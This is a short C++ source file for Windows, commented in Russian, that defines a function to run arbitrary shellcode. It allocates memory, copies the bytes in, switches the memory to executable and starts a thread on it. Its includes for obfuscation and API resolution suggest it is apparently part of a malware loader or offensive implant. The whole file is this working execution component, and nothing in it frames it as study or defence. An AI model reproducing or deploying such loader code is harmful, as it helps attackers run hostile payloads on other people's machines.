#include <stdint.h>
#include <windows.h>

#include "Utils/obfuscate.h"
#include "api_resolver/resolver.h"
#include "execute.h"
#include "crt/vector.h"
#include "crt/Mystring.h"

bool ExecuteShellCode(Vector<BYTE> shellcode) {
    if (shellcode.empty()) {
     
        return false;
    }

    // 1. Выделяем память в своем процессе с правами Read-Write
    LPVOID pMem = VirtualAlloc(NULL, shellcode.size(), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pMem) {
         
        return false;
    }

    // 2. Копируем шеллкод в выделенный буфер
    for (usize i = 0; i < shellcode.size(); ++i) {
        ((unsigned char*)pMem)[i] = shellcode[i];
    }

    // 3. Меняем защиту памяти на Read-Execute (RX)
    DWORD oldProtect = 0;
    if (!VirtualProtect(pMem, shellcode.size(), PAGE_EXECUTE_READ, &oldProtect)) {
   
        VirtualFree(pMem, 0, MEM_RELEASE);
        return false;
    }

    // 4. Создаем поток для выполнения шеллкода
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)pMem, NULL, 0, NULL);
    if (!hThread) {
 
        VirtualFree(pMem, 0, MEM_RELEASE);
        return false;
    }

 
    // Ожидаем завершения потока
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);

    return true;
}